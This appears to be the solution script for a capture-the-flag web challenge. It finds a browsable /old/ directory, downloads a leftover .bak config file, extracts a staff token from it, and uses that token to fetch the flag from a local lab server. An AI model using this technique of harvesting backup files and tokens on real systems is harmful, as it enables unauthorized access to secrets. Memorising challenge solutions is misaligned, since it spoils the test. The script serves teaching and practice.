#!/usr/bin/env python3
"""Solution for web-easy-backup-file ("Status Desk").

The homepage mentions /old/, which is browsable. Directory listing shows a
config backup left behind by the previous deploy, and the backup contains the
staff token that /staff/flag.php wants.

This is information disclosure (CWE-538 / CWE-530): the secret was never
*broken*, it was published. Easy challenge, but the failure mode is extremely
common — editors that append .bak/.old/~, and deploy scripts that copy the
whole working directory.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8103]
"""
import argparse
import re
import sys
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def get(url: str) -> str:
    with urllib.request.urlopen(url, timeout=10) as r:
        return r.read().decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8103")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    listing = get(base + "/old/")
    print("[*] /old/ is browsable")
    names = sorted(set(re.findall(r'href="([^"?/][^"]*)"', listing)))
    print("[*] index:", ", ".join(names))

    bak = next((n for n in names if n.endswith(".bak")), None)
    if bak is None:
        print("[-] no backup file in the listing")
        return 1

    src = get(f"{base}/old/{bak}")
    print(f"[*] {bak} is {len(src)} bytes of source, unparsed")
    token = re.search(r"staff_token'\s*=>\s*'([^']+)'", src)
    if not token:
        print("[-] no token in the backup")
        return 1
    print(f"[*] staff token: {token.group(1)}")

    body = get(f"{base}/staff/flag.php?token={token.group(1)}")
    print(body.strip())
    m = FLAG_RE.search(body)
    if not m:
        print("[-] token rejected")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
